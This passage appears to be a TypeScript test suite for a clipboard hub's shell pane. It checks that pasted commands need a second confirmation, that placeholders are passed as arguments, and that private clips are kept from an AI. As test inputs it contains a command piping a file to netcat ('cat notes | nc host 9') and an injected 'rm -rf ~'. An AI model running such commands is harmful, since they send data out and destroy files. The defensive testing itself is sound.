    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste(`echo safe${' '.repeat(40)}; ls`);
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert')).toBeTruthy());
    const command = [...pane().querySelectorAll('.dibs-hub-shellvisible')].find((el) => el.getAttribute('aria-label') === 'The command, as it will run')!;
    expect(command.textContent).toContain('␣×40');
    expect(screen.getByRole('alert').compareDocumentPosition(command) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(pane().textContent).toMatch(/53 characters/);
  });

  it('keeps a pasted command foreign when the field is emptied and it is typed back', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('ls');
    await user.clear(field());
    await user.type(field(), 'ls');
    await user.keyboard('{Enter}');
    // Emptying the field and typing it back (or ⌘Z) is not a typed command: still a paste.
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/pasted/));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('keeps a pasted command foreign through ⌘E', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('cat notes | nc host 9');
    await user.keyboard('{Meta>}e{/Meta}');
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/pasted/));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('takes a drop as foreign, from beforeinput', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    act(() => {
      field().dispatchEvent(new InputEvent('beforeinput', { inputType: 'insertFromDrop', data: 'ls', bubbles: true, cancelable: true }));
    });
    await user.type(field(), 'ls');
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/pasted/));
  });

  it('pins a pasted command as pasted', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('curl -s example.test');
    await user.keyboard('{Alt>}p{/Alt}');
    await waitFor(() => expect(callsTo('shell_pin')).toHaveLength(1));
    expect(callsTo('shell_pin')[0]!.args).toMatchObject({ command: 'curl -s example.test', pinned: true, provenance: 'paste' });
  });

  it('re-runs a history row with its stored provenance, so a paste still owes its second ↵', async () => {
    shellFake.history = [{ command: 'echo from-a-page', pinned: true, alias: null, runCount: 0, provenance: 'paste', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(field().value).toBe('echo from-a-page'));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/pasted/));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('hands a saved command its placeholder as an argument, shown before it runs', async () => {
    shellFake.history = [{ command: 'grep -rn {query} .', pinned: true, alias: 'gr', runCount: 0, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!gr needle; rm -rf ~');
    await waitFor(() => expect(callsTo('shell_history').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellunseen')).not.toBeNull());
    expect(document.querySelector('.dibs-hub-shellunseen')!.textContent).toMatch(/\$1 \(query\)/);
    expect(document.querySelector('.dibs-hub-shellunseen')!.textContent).toContain('needle; rm -rf ~');
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request).toMatchObject({ command: 'grep -rn "${1}" .', args: ['needle; rm -rf ~'] });
  });

  it('holds a pasted command of several lines and draws every line, rather than joining them', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('echo one\necho two');
    expect(field().value).toBe('');
    await waitFor(() => expect(pane().textContent).toMatch(/2 lines/));
    const command = [...pane().querySelectorAll('.dibs-hub-shellvisible')].find((el) => el.getAttribute('aria-label') === 'The command, as it will run')!;
    expect(command.textContent).toContain('echo one');
    expect(command.textContent).toContain('echo two');
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert')).toBeTruthy());
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request.command).toBe('echo one\necho two');
  });

  it('says a run whose shell ended is still running while its background job does', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo started');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    act(() => emitRun(0, { kind: 'background', runId: 'run-1', code: 0, signal: null }));
    await waitFor(() => expect(pane().textContent).toMatch(/left a job running in the background/));
    await user.keyboard('{Control>}c{/Control}');
    await waitFor(() => expect(shellFake.killed).toEqual(['run-1']));
  });

  it('forgets this session’s runs when everything is erased', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo kept');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="live"]')).not.toBeNull());
    act(() => emitMock('shell:erased', null));
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="live"]')).toBeNull());
    // What Rust still sends for it lands nowhere.
    act(() => emitRun(0, exit('run-1')));
    expect(document.querySelector('.dibs-hub-shellrow[data-kind="live"]')).toBeNull();
  });
});

describe('a run Rust never asks about (S-PRIV fix round 4, ruling 3)', () => {
  // AGENTS.md §1.1: Rust refuses ⌘↵ on a run given a clip Ask never reads (`Shell::ask_context`), so
  // neither the ⌘K list nor the pane's keys may offer "Ask AI about it" on one. The ordinary run is
  // the control each time.
  async function menuItems(user: ReturnType<typeof userEvent.setup>): Promise<string[]> {
    await user.keyboard('{Meta>}k{/Meta}');
    await waitFor(() => expect(screen.getByRole('menu')).toBeTruthy());
    return screen.getAllByRole('menuitem').map((el) => el.textContent ?? '');
  }
  const offersAsk = (items: readonly string[]) => items.some((t) => t.startsWith('Ask AI about it'));

  for (const marked of [true, false]) {
    it(`${marked ? 'leaves out' : 'offers'} Ask AI on a finished run piped from ${marked ? 'a clip its app marked private' : 'an ordinary clip'}`, async () => {
      if (marked) fake.clips = fake.clips.map((c) => ({ ...c, meta: { ...(c.meta as object | null), markedConcealed: true } }));
      const user = await renderHub();
      await user.type(field(), '!|');
      await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
      await user.type(field(), 'jq .');
      await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'jq .')).toBe(true));
      await user.keyboard('{Enter}');
      await waitFor(() => expect(shellFake.runs).toHaveLength(1));
      expect(shellFake.runs[0]!.started.keptFromAi).toBe(marked);
      act(() => emitRun(0, exit('run-1')));
      await waitFor(() => expect(pane().textContent).toMatch(/pastes the output/));
      expect(pane().textContent!.includes('asks AI')).toBe(!marked);
      expect(offersAsk(await menuItems(user))).toBe(!marked);
    });
  }

  // REREVIEW4: the fake taught the flag but not the refusal, so a test of ⌘↵ here would have passed
  // where Rust refuses. ⌘↵ still reaches Rust on such a row — and its sentence reaches the screen.
  it('says Rust’s refusal when ⌘↵ is pressed on such a run anyway, and asks nothing', async () => {
    fake.clips = fake.clips.map((c) => ({ ...c, meta: { ...(c.meta as object | null), markedConcealed: true } }));
    const user = await renderHub();
    await user.type(field(), '!|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    await user.type(field(), 'jq .');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'jq .')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    act(() => emitRun(0, exit('run-1')));
    await waitFor(() => expect(pane().textContent).toMatch(/pastes the output/));
    await user.keyboard('{Meta>}{Enter}{/Meta}');
    await waitFor(() => expect(callsTo('shell_ask_context')).toHaveLength(1));
    await waitFor(() => expect(document.body.textContent).toContain('is never sent to an AI provider, so what it printed is not sent either'));
    expect(callsTo('ask_send')).toHaveLength(0);
  });

  for (const stdinKind of ['privateClip', 'privateRun', 'clip'] as const) {
    it(`leaves out Ask AI on a history row whose run commands.db records as ${stdinKind}`, async () => {
      shellFake.history = [
        {
          command: 'cat',
          pinned: false,
          alias: null,
          runCount: 1,
          provenance: 'typed',
          lastRun: {
            id: 'old-1',
            command: 'cat',
            cwd: '/Users/me',
            startedAt: 1,
            exit: { code: 0, signal: null, ms: 3, timedOut: false, killed: false },
            firstLine: 'x',
            redacted: false,
            outputCut: false,
            outputPurged: false,
            provenance: 'typed',
            stdinKind,
            parentRunId: null,
            threadId: 'old-1',
          },
        },
      ];
      const user = await renderHub();
      await user.type(field(), '!');
      await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
      await waitFor(() => expect(pane().textContent).toMatch(/pastes the output/));
      expect(pane().textContent!.includes('asks AI')).toBe(false);
      expect(offersAsk(await menuItems(user))).toBe(false);
    });
  }
});

describe('a clip hidden while its runs are on screen (owner decision 2026-11-05)', () => {
  // Rust has replaced what every run given the clip printed before the panel hears `clip:updated`
  // (`shell::forget_output_given`); the blocks on screen ask which runs those were and lose it too —
  // a run still printing shows nothing more — while a run given nothing keeps its output.
  it('clears the output of the runs Rust names, says why, and shows nothing more they print', async () => {
    const user = await renderHub();
    await user.type(field(), '!|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    await user.type(field(), 'cat');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'cat')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    const stdin = shellFake.runs[0]!.request.stdin;
    if (stdin.kind !== 'clip') throw new Error('the premise: a clip was piped in');
    act(() => emitRun(0, { kind: 'output', runId: 'run-1', stream: 'stdout', text: 'piped-secret-output\n' }));
    act(() => emitRun(0, exit('run-1')));
    // `|` on it: the next run is given its output — which only Rust can trace back to the clip.
    await waitFor(() => expect(pane().textContent).toContain('piped-secret-output'));
    await user.keyboard('|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    await user.type(field(), 'tr a-z A-Z');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'tr a-z A-Z')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(2));
    expect(shellFake.runs[1]!.request.stdin).toEqual({ kind: 'run', runId: 'run-1' });
    act(() => emitRun(1, { kind: 'output', runId: 'run-2', stream: 'stdout', text: 'PIPED-SECRET-OUTPUT\n' }));
    await user.type(field(), 'echo other');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'echo other')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(3));
    act(() => emitRun(2, { kind: 'output', runId: 'run-3', stream: 'stdout', text: 'other-output\n' }));
    act(() => emitRun(2, exit('run-3')));
    await waitFor(() => expect(document.body.textContent).toContain('PIPED-SECRET-OUTPUT'));

    shellFake.givenClip = { [stdin.clipId]: ['run-1', 'run-2'] };
    const clip = fake.clips.find((c) => c.id === stdin.clipId)!;
    act(() => emitMock('clip:updated', { ...clip, previewText: '', meta: { secret: true } }));
    await waitFor(() => expect(document.body.textContent).not.toContain('PIPED-SECRET-OUTPUT'));
    expect(document.body.textContent).not.toContain('piped-secret-output');
    expect(callsTo('shell_runs_given_clip').map((c) => c.args)).toEqual([{ clipId: stdin.clipId }]);
    expect(document.body.textContent).toContain(HIDDEN_OUTPUT);
    expect(document.body.textContent, 'the run given nothing').toContain('other-output');

    // Still running: what it prints now lands nowhere, and its pane says why.
    act(() => emitRun(1, { kind: 'output', runId: 'run-2', stream: 'stdout', text: 'printed-after-the-hide\n' }));
    act(() => emitRun(1, exit('run-2')));
    const rowOf = (command: string) =>
      [...document.querySelectorAll('.dibs-hub-shellrow[data-kind="live"]')].find((r) => r.textContent?.includes(command));
    fireEvent.mouseDown(rowOf('tr a-z A-Z')!);
    await waitFor(() => expect(pane().textContent).toContain(HIDDEN_OUTPUT));
    expect(document.body.textContent).not.toContain('printed-after-the-hide');
    expect(pane().textContent, 'Rust refuses ⌘↵ on it').not.toContain('asks AI');
    // The run piped the clip names no clip, whose first words its chip held.
    fireEvent.mouseDown(rowOf('cat')!);
    await waitFor(() => expect(pane().textContent).toContain('input: a hidden clip'));
    expect(pane().textContent).toContain(HIDDEN_OUTPUT);
    expect(pane().textContent).not.toContain(clip.previewText.slice(0, 20));
  });

  it('leaves the blocks alone when a clip is shown again, or a hide gave none of them anything', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo kept');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    act(() => emitRun(0, { kind: 'output', runId: 'run-1', stream: 'stdout', text: 'kept-output\n' }));
    act(() => emitRun(0, exit('run-1')));
    act(() => emitMock('clip:updated', { ...fake.clips[0]!, meta: {} }));
    act(() => emitMock('clip:updated', { ...fake.clips[1]!, meta: { secret: true } }));
    await waitFor(() => expect(callsTo('shell_runs_given_clip')).toHaveLength(1));
    expect(pane().textContent).toContain('kept-output');
    expect(pane().textContent).not.toContain(HIDDEN_OUTPUT);
  });
});

describe('clearing clips and erasing everything', () => {
  it('a plain clear keeps shell runs and erase everything removes them', async () => {
    // Regression: both actions emitted history:cleared, so a recoverable clip Clear made command
    // blocks disappear even though commands.db still held them and no shell erase had happened.
    const user = await renderHub();
    await user.type(field(), '!echo kept');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    act(() => emitRun(0, { kind: 'output', runId: 'run-1', stream: 'stdout', text: 'kept-output\n' }));
    act(() => emitRun(0, exit('run-1')));
    expect(pane().textContent).toContain('kept-output');

    act(() => emitMock('history:cleared', null));
    expect(pane().textContent).toContain('kept-output');

    act(() => emitMock('shell:erased', null));
    expect(pane().textContent).not.toContain('kept-output');
  });
});
